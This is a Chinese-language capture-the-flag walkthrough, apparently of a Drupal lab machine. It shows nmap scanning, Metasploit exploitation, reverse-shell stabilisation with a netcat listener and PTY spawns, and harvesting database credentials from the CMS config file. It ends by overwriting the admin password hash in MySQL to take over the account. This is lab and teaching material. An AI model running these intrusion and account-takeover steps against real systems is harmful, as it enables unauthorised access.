# 攻击主机

## 一：获取主机IP/获取端口

同一局域网：扫描c端：

**1. 快速发现C段存活主机**

```bash
# 内网环境：使用ARP扫描，速度最快且不受防火墙ICMP限制
nmap -sn -PR 192.168.1.0/24

# 外网/跨网段：使用TCP SYN Ping探测常见端口，绕过禁Ping策略
nmap -sn -PS22,80,443 -T4 192.168.1.0/24

```



```
nmap -sC -sV 192.168.158.130 # 默认脚本 + 版本

nmap -p- -min-rate 5000 192.168.158.130 # 全端口，五千包/秒

nmap -sV --version-all 192.168.158.130 # 把所有版本探针都试一遍，慢但准

nmap -p80 --script http-headers,http-title 192.168.158.130

nmap -Pn 192.168.158.130 # 禁 ping 的主机，跳过发现阶段
```

-min-rate 是每秒最少发包数，调高会丢包，扫完发现结果比上次少就是调过头了。

## 二：从端口服务里面寻找漏洞：

查看CMS服务具体服务和版本，使用msfconsole查询该cms的漏洞

这先接入的是meterpreter

再输入shell转为shell

获取会话后先搞个shell,为了更美观以及操作更方便，使用如下命令获取一个PTY

```
python -c 'import pty; pty.spawn("/bin/bash")'
//补充：
1.PTY是Pseudo TeletYpe的缩写，我们一般称之为伪终端；
2.之所以称之为伪终端，是因为它的功能和行为类似于终端，但适用于任意两个端点；
3.这种微小的差异使多个PTY能够在同一 TTY 的上下文中共存。
4.python的pty模块定义了用于处理伪终端概念的操作：启动另一个进程并能够以编程方式写入和读取
其控制终端。
```

![image-20261119183202369](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261119183202369.png)

## 在meterpreter转shell中的关键流程

1.先来到meterpreter界面输入shell

进入shell交互界面，发现是没有回显的，我们需要搞一个伪终端
2.制作伪终端**Shell** 稳定化(PTY)

```
python：需要下载
python3 -c 'import pty; pty.spawn("/bin/bash")'
script：liunx自带
script -qc /bin/bash /dev/null
perl:系统自带
perl -e 'exec "/bin/sh";'
rlwrap：需装：sudo apt install rlwrap
rlwrap nc -lvnp 4444
```

```
升级：
export TERM=xterm
```

在反弹 Shell 升级流程中，它解决的是"终端能力描述"问题：执行后 clear、vi、nano、top 这类依赖终端类型的命令才能正常工作。



flag1

Every good CMS needs a config file - and so do you.

![image-20261119183234541](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261119183234541.png)

flag2

databases = array (
  'default' => 
  array (
    'default' => 
    array (
      'database' => 'drupaldb',
      'username' => 'dbuser',
      'password' => 'R0ck3t',
      'host' => 'localhost',
      'port' => '',
      'driver' => 'mysql',
      'prefix' => '',
    ),
  ),
);

![image-20261119184142246](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261119184142246.png)

现在我们得到数据库的名字和密码了可以直接访问他的数据库得到账号和密码

```
mysql -u dbuser -p 
passworld:R0ck3t
```

![image-20261120112317347](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261120112317347.png)

找到数据库结构两个库：

```
drupaldb，information_schema
```

![image-20261120112651492](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261120112651492.png)

使用information_schema库看看表名（tables）和列名（columns）

```
use information_schema；
show tables;

```

在数据库中找到客户登录的账号密码

```
select * from users
/G 的作用是将查到的结构旋转90度变成纵向：
```

可以看到明显账号，但是密码是加密的，尝试一下是否能够解出来



![image-20261123082020642](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123082020642.png)

呃呃呃，看来是解不出来，那就换一种方法。

![image-20261123082855037](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123082855037.png)

我们可以尝试在官网上创建一个账号然后使用我们创建的密码来进行更改。

草，创建不了。

还是寻找这个密码的配置文件，看看他到底是怎么加密的，在用这个加密方式帮我i们加密密码。

```
find . -name "*hash*"  
使用find在目录里找加密方式。

```

![image-20261123092531082](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123092531082.png)

也是成功找到hash文件啊

现在对我们要修改的密码进行加密

![image-20261123092620943](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123092620943.png)

```
password: admin                 
hash: $S$DrRNqwb1uyX3Hg5VgbJS.FJ7Jl./SmUxEjR9gwtnlr1miRcaPnZa
```

改密码

```
查询：
SELECT * FROM users ;
更改：
UPDATE users SET pass = "$S$DrRNqwb1uyX3Hg5VgbJS.FJ7Jl./SmUxEjR9gwtnlr1miRcaPnZa" WHERE uid = 1;
```

![image-20261123093320386](C:\Users\ASUS\AppData\Roaming\Typora\typora-user-images\image-20261123093320386.png)

可以看到我们成功获取到admin权限了。
